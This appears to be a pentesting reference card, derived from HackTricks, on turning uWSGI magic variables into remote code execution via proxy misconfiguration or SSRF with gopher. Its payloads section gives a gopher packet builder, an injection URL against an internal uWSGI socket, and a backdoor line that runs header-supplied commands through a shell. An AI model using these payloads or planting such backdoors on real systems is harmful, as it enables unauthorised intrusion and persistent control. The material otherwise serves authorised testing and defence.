# uWSGI / WSGI Magic-Variable Exploitation

`network-services-pentesting/pentesting-web/wsgi.md` · **tech** · [raw HackTricks page](../../../knowledge/raw/network-services-pentesting/pentesting-web/wsgi.md)

> uWSGI 'magic variables' (UWSGI_FILE/SCRIPT/MODULE/CALLABLE) carried in the uwsgi param bag let an attacker who controls those params load and execute arbitrary Python as a WSGI app — RCE — reachable via proxy misconfig or SSRF+gopher.

## Fire when you see (fingerprints)
- Python app served behind uWSGI (uwsgi protocol socket, e.g. socket=127.0.0.1:3031)
- nginx config with include uwsgi_params + uwsgi_pass unix:/run/uwsgi/app.sock
- nginx mapping user input into uwsgi params: uwsgi_param UWSGI_FILE $arg_f / UWSGI_MODULE $http_x_mod / UWSGI_CALLABLE $arg_c
- Apache mod_proxy_uwsgi in front of a Python backend
- internal uWSGI TCP socket reachable from an SSRF primitive
- Werkzeug/Flask/Django backend behind uWSGI


## Detection
- Fingerprint the front proxy and uWSGI version
- Look for query args / headers that map into uwsgi params (UWSGI_FILE, UWSGI_MODULE, UWSGI_CALLABLE, UWSGI_SETENV, UWSGI_PYHOME, UWSGI_CHDIR)
- Check for a file-write/upload primitive giving a predictable path to combine with UWSGI_FILE
- Probe for an internal uwsgi socket via SSRF (gopher)


## Exploitation
- UWSGI_FILE=/path/to/file.py -> loads & executes arbitrary Python file as WSGI app (RCE)
- UWSGI_SCRIPT module.path:callable + SCRIPT_NAME -> load script as new app
- UWSGI_MODULE + UWSGI_CALLABLE + SCRIPT_NAME -> load arbitrary module and call function
- UWSGI_SETENV -> set env vars (e.g. DJANGO_SETTINGS_MODULE=malicious.settings, PYTHONPATH persistence)
- UWSGI_PYHOME -> switch virtualenv to attacker-controlled packages; UWSGI_CHDIR -> change working dir
- SSRF+gopher: craft raw uwsgi binary packet and inject UWSGI_FILE against internal 127.0.0.1:3031 socket
- Chain with file upload/write: drop malicious.py then force-load it via UWSGI_FILE


## Escalation
- RCE -> persistent file-based backdoor WSGI app (reads cmd from HTTP_X_CMD header, runs via subprocess) at chosen SCRIPT_NAME
- Environment-based persistence via UWSGI_SETENV PYTHONPATH
- Info disclosure WSGI app dumping os.environ + wsgi environ
- UWSGI_CHDIR + file-serving helper to browse sensitive dirs
- Privesc if uWSGI runs elevated (root-owned sockets/pids) — drop privileged-owned files, manipulate worker/process model


## Payloads
```
nginx misconfig: uwsgi_param UWSGI_FILE $arg_f;  then  /app/?f=/tmp/backdoor.py
uwsgi protocol: 4-byte header [modifier1=0][datasize LE 2][modifier2=0] + body of [key_len LE2][key][val_len LE2][val]
gopher packet builder: body=join(struct.pack('<H',len(k))+k+struct.pack('<H',len(v))+v); pkt=\x00+len+\x00+body; gopher://host:port/_+quote(pkt)
gopher://127.0.0.1:3031/_...UWSGI_FILE=/app/profiles/malicious.py...SCRIPT_NAME=/malicious.py
backdoor.py: subprocess.run(base64.b64decode(environ['HTTP_X_CMD']),shell=True,...)
```


## Tools
- gopher:// SSRF payload crafting (Python struct packet builder)
- cfreal/ten-style frameworks for chaining (referenced generally)


## Notes
- Magic variables are NOT HTTP headers — they are uwsgi params injected by the proxy; exploitation needs the proxy to map user data into them OR raw uwsgi via SSRF/gopher
- CVE-2023-27522 (httpd 2.4.30–2.4.55) & CVE-2024-24795 (fixed 2.4.59; uWSGI 2.0.26) response-splitting/desync in mod_proxy_uwsgi — not direct RCE but chainable to reach backend-only routes/sockets
- uWSGI 2.0.26 changelog: 'let httpd handle CL/TE for non-http handlers'


## Related
- werkzeug.md
- ssrf-server-side-request-forgery/README.md
- CVE-2023-27522 (mod_proxy_uwsgi response smuggling)
- CVE-2024-24795 (httpd response splitting / desync)

